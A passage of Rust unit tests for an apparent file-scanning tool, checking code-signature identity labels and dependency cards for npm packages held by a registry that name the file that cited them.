                    "identifier": claim("com.foxveil.Installer", "macho.code_signature.identifier"),
                    "name": claim("Installer", "macho.code_signature.identifier"),
                    "trust": "ad_hoc"
                })
            )
            .as_deref(),
            Some("com.foxveil.Installer \u{b7} ad-hoc signed")
        );

        // Filename fallback and tar builder usernames are not claimed identities.
        assert_eq!(
            from_json(
                "tar.gz",
                "release-1.0.0.tar.gz",
                serde_json::json!({
                    "name": claim("release", "file.basename"),
                    "version": claim("1.0.0", "file.basename"),
                    "authors": [{"name": "runner", "role": "builder", "source": "archive.builder.unames"}],
                    "trust": "unsigned"
                })
            ),
            None
        );
    }

    /// A package nothing fetched, held by its registry, is a card with no
    /// file of its own. It names the file that cited it, or a Lua
    /// `require "smb"` reads as an unexplained npm hold.
    #[test]
    fn a_registry_only_card_names_the_file_that_cited_it() {
        let report = terminal_report(serde_json::json!({
            "version": "3",
            "files": [
                {"id": 0, "path": "pack.iso", "depth": 0,
                 "file_type": "iso", "sha256": "root", "size": 10, "findings": []},
                {"id": 1, "path": "pack.iso!!scripts/stuxnet-detect.nse", "depth": 1,
                 "file_type": "javascript", "sha256": "cites", "size": 8, "findings": []}
            ]
        }));
        let edge: FetchRecord = serde_json::from_value(serde_json::json!({
            "source_sha256": "cites",
            "kind": "command",
            "locator": "pkg:npm/smb",
            "fetched_at": 1,
            "served": "network",
            "outcome": "skipped",
        }))
        .unwrap();
        let mut record = crate::test_registry("npm", "smb", "");
        record.security_hold = Some(true);
        let registries = vec![DependencyRegistry {
            locator: "pkg:npm/smb".to_owned(),
            provenance: crate::provenance::RegistryProvenance::from_record_sources(record, &[]),
            file_id: 99,
            artifact_skip: None,
        }];
        let edges = [edge];
        let fetched = Fetched {
            edges: &edges,
            deps: &[],
            registries: &registries,
        };
        let index = ReportIndex::new(&report);
        let cards = dependency_cards(fetched, &report, &index, false);
        let [card] = cards.as_slice() else {
            panic!("one card expected, got {}", cards.len());
        };
        let paths: Vec<&str> = card.evidence.iter().map(|e| e.path.as_str()).collect();
        assert_eq!(paths, ["scripts/stuxnet-detect.nse"]);
    }
}
